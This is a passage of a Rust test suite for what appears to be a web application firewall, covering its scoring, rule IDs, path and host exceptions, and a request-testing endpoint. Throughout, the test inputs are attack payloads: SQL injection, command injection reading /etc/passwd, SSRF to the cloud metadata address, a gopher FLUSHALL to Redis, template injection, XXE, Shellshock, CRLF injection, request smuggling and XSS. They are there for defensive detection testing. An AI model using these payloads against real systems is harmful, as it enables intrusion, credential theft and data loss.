        let strong = check(&info, Some(br#"{"q":"1 or 1=1"}"#), &m).unwrap();
        assert!(!strong.confident, "{strong:?}");
        assert_eq!(strong.description, "SQL injection (score 10, json q: a condition that is always true or false)");
        assert!(check(&info, Some(br#"{"q":"x; cat /etc/passwd"}"#), &m).unwrap().confident, "certain wherever it is");
        // double encoding: half as much again
        let eval = evaluate(&get("/s?q=%2527%2520or%25201%253D1"), None, &m);
        assert_eq!(eval.score, 30, "{eval:#?}");
        assert!(eval.fields[0].context.iter().any(|c| c.contains("second round")));
    }

    #[test]
    fn the_request_as_a_whole() {
        let m = medium();
        // a weak finding alone passes at medium...
        let probe = get("/f?file=../x");
        assert!(check(&probe, None, &m).is_none());
        // ...but not from a known abuser, or after attacks from the same address
        let abuser = ReqInfo { threat: 80, ..probe.clone() };
        let eval = evaluate(&abuser, None, &m);
        assert_eq!((eval.score, eval.bonus, eval.hit()), (12, 5, true), "{eval:#?}");
        assert!(check_with(&probe, None, &m, 20).is_some());
        assert!(check_with(&probe, None, &m, 3).is_none());
        // and a clean request from either is never touched
        assert_eq!(evaluate_with(&ReqInfo { threat: 100, ..get("/f?file=a.txt") }, None, &m, 200).score, 0);
        // findings in three arguments
        let spray = get("/s?a=../x&b=../y&c=../z");
        let eval = evaluate(&spray, None, &m);
        assert!(eval.hit() && eval.bonus == 5, "{eval:#?}");
        // none of it lifts prose or a conversation
        let info = ReqInfo { threat: 100, ..req("POST", "/api/chat", &[("content-type", "application/json")]) };
        let body = json!({ "message": "My script does this:\n```\ncat ../../etc/passwd; ls && whoami\n```\nwhy?" }).to_string();
        let eval = evaluate_with(&info, Some(body.as_bytes()), &m, 200);
        assert_eq!(eval.bonus, 0);
        assert!(!eval.hit());
        // what the edge remembers of an address
        let ip: IpAddr = "203.0.113.200".parse().unwrap();
        assert_eq!(recent(ip), 0);
        remember(ip, 20);
        remember(ip, 20);
        assert!((39..=40).contains(&recent(ip)));
    }

    #[test]
    fn more_kinds_of_attack() {
        let m = medium();
        for (uri, want) in [
            ("/fetch?url=http://169.254.169.254/latest/meta-data/iam/", "100008"),
            ("/fetch?url=http://0x7f000001:6379/", "100008"),
            ("/p?u=gopher://127.0.0.1:6379/_FLUSHALL", "100008"),
            ("/hello?name={{7*7}}", "100009"),
            ("/hello?name={{''.__class__.__mro__[1].__subclasses__()}}", "100009"),
            ("/x?q=http://abc.oastify.com", "100006"),
            ("/a%00.php", "100003"),
            ("/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", "100003"),
            ("/r?next=%0d%0aSet-Cookie:+admin=1", "100011"),
        ] {
            assert_eq!(rule(&get(uri), None, &m).as_deref(), Some(want), "{uri}: {:#?}", evaluate(&get(uri), None, &m));
        }
        let info = req("POST", "/upload", &[("content-type", "application/xml")]);
        let xxe = b"<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>";
        assert_eq!(rule(&info, Some(xxe), &m).as_deref(), Some("100010"));
        // headers the detectors read, and cookies one by one
        let info = req("GET", "/", &[("referer", "https://x.example/?q=' or 1=1 --")]);
        assert_eq!(rule(&info, None, &m).as_deref(), Some("100001"));
        let info = req("GET", "/", &[("cookie", "theme=dark; uid=1%27%20or%20%271%27%3D%271")]);
        assert_eq!(rule(&info, None, &m).as_deref(), Some("100001"));
        let info = req("GET", "/cgi-bin/status", &[("user-agent", "() { :; }; /bin/bash -c 'id'")]);
        assert_eq!(rule(&info, None, &m).as_deref(), Some("100004"));
        let info = req("POST", "/", &[("content-length", "5"), ("transfer-encoding", "chunked")]);
        assert_eq!(rule(&info, None, &m).as_deref(), Some("100011"));
        // a cookie with JSON in it, a referer with a search, an odd header elsewhere are fine
        let info = req("GET", "/", &[("cookie", "prefs={\"a\":\"b\"}; cart=1,2,3"), ("referer", "https://www.example.com/search?q=o'reilly+books"), ("accept", "text/html, */*; q=0.01")]);
        assert_eq!(rule(&info, None, &m), None);
    }

    #[test]
    fn exceptions_leave_rules_out_where_they_say() {
        let ex = |v: serde_json::Value| -> Exception { serde_json::from_value(v).unwrap() };
        let info = req("POST", "/v1/tools/run?debug=1", &[("content-type", "application/json")]);
        let body = br#"{"command":"ls -la; whoami"}"#;
        assert_eq!(rule(&info, Some(body), &medium()).as_deref(), Some("100004"));
        // command injection in the body of /v1/*
        let s = Settings { waf_exceptions: vec![ex(json!({ "paths": ["/v1/*"], "rules": ["100004"], "parts": ["body"] }))], ..medium() };
        let eval = evaluate(&info, Some(body), &s);
        assert!(!eval.hit(), "{eval:#?}");
        assert_eq!(eval.fields[0].excepted, vec!["100004".to_string()]);
        // but not in the query, not other rules, not other paths or hosts
        let q = req("POST", "/v1/tools/run?x=;cat+/etc/passwd", &[("content-type", "application/json")]);
        assert!(check(&q, Some(b"{}"), &s).is_some());
        assert!(check(&info, Some(br#"{"command":"<script>alert(1)</script>"}"#), &s).is_some());
        let other = req("POST", "/v2/run", &[("content-type", "application/json")]);
        assert!(check(&other, Some(body), &s).is_some());
        let s = Settings { waf_exceptions: vec![ex(json!({ "hosts": ["*.example.com"] }))], ..medium() };
        assert!(check(&info, Some(body), &s).is_none(), "a whole host");
        assert!(check(&ReqInfo { host: "example.com".into(), ..info.clone() }, Some(body), &s).is_some(), "*.name is not the name itself");
        assert!(check(&ReqInfo { host: "api.example.com:8443".into(), ..info.clone() }, Some(body), &s).is_none());
        let off = Settings { waf_exceptions: vec![ex(json!({ "hosts": ["api.example.com"], "enabled": false }))], ..medium() };
        assert!(check(&info, Some(body), &off).is_some(), "a disabled exception");
        let exact = Settings { waf_exceptions: vec![ex(json!({ "paths": ["/v1/tools/run"] }))], ..medium() };
        assert!(check(&info, Some(body), &exact).is_none());

        // checking them
        assert!(validate(&[ex(json!({ "hosts": ["*.example.com", "a.b"], "paths": ["/x", "/v1/*"], "rules": ["100001"], "parts": ["uri", "body"] }))]).is_ok());
        for bad in [json!({ "hosts": ["Example.com"] }), json!({ "paths": ["v1"] }), json!({ "paths": ["/a*b"] }), json!({ "rules": ["999"] }), json!({ "parts": ["cookie"] })] {
            assert!(validate(&[ex(bad.clone())]).is_err(), "{bad}");
        }
        assert!(validate(&vec![ex(json!({})); MAX_EXCEPTIONS + 1]).is_err());
        // and a zone's settings with them
        assert!(Settings { waf_sensitivity: "extreme".into(), ..medium() }.validate().is_err());
        assert!(Settings { waf_exceptions: vec![ex(json!({ "rules": ["x"] }))], ..medium() }.validate().is_err());
    }

    #[test]
    fn json_strings_are_read_leniently() {
        let strings = json_strings(r#"{"a":"x\ny","b":["A😀", 1, true],"c":{"d":"q\"uote"}} {"e":"f"#);
        let got: Vec<(String, String)> = strings.iter().map(|s| (s.key.clone(), s.value.clone())).collect();
        let tops: Vec<&str> = strings.iter().map(|s| s.top.as_str()).collect();
        assert_eq!(tops, ["a", "a", "b", "b", "c", "c", "c", "e", "e"]);
        assert_eq!(
            got,
            vec![
                ("".into(), "a".into()),
                ("a".into(), "x\ny".into()),
                ("".into(), "b".into()),
                ("b".into(), "A\u{1f600}".into()),
                ("".into(), "c".into()),
                ("".into(), "d".into()),
                ("d".into(), "q\"uote".into()),
                ("".into(), "e".into()),
                ("e".into(), "f".into()),
            ]
        );
        // escapes hiding a payload are undone
        let info = req("POST", "/api", &[("content-type", "application/json")]);
        assert!(check(&info, Some(br#"{"q":"<script>alert(1)</script>"}"#), &medium()).is_some());
    }

    #[test]
    fn trying_a_request() {
        let mut zone = Settings::default();
        let t = |v: serde_json::Value| -> Try { serde_json::from_value(v).unwrap() };
        let body = String::from_utf8(agent_conversation()).unwrap();
        let ok = try_request("example.com", &zone, t(json!({ "url": "/v1/messages?beta=true", "headers": { "Content-Type": "application/json", "X-Api-Key": "k" }, "body": body }))).unwrap();
        assert_eq!((ok["action"].as_str(), ok["evaluation"]["conversation"].as_bool()), (Some("pass"), Some(true)), "{ok:#}");
        assert!(ok["evaluation"]["fields"][0]["why"][0].is_string(), "{ok:#}");
        let bad = try_request("example.com", &zone, t(json!({ "method": "get", "url": "https://api.example.com/x?host=1;cat+/etc/passwd" }))).unwrap();
        assert_eq!((bad["action"].as_str(), bad["rule_id"].as_str(), bad["counts_for_auto_firewall"].as_bool()), (Some("block"), Some("100004"), Some(true)), "{bad:#}");
        // with other settings for the try
        let low = try_request("example.com", &zone, t(json!({ "url": "/item?id=1+or+1=1", "waf_sensitivity": "low" }))).unwrap();
        assert_eq!(low["action"], "pass");
        let excepted = try_request("example.com", &zone, t(json!({ "url": "/item?id=1+or+1=1", "waf_exceptions": [{ "rules": ["100001"] }], "headers": [["user-agent", "x"]] }))).unwrap();
        assert_eq!(excepted["action"], "pass");
        zone.waf = "log".into();
        assert_eq!(try_request("example.com", &zone, t(json!({ "url": "/.env" }))).unwrap()["action"], "log");
        // and what it refuses
        for v in [json!({ "url": "/", "waf_sensitivity": "max" }), json!({ "url": "/", "headers": 3 }), json!({ "url": "/", "body": "a", "body_base64": "YQ==" }), json!({ "url": "x/y" })] {
            assert!(try_request("example.com", &zone, t(v.clone())).is_err(), "{v}");
        }
        assert!(serde_json::from_value::<Try>(json!({ "url": "/", "nope": 1 })).is_err());
    }

    #[test]
    fn old_settings_read_as_the_defaults() {
        let s: Settings = serde_json::from_value(json!({ "waf": "block" })).unwrap();
        assert_eq!((s.waf_sensitivity.as_str(), s.waf_relax_authenticated, s.waf_exceptions.len()), ("medium", false, 0));
    }
}
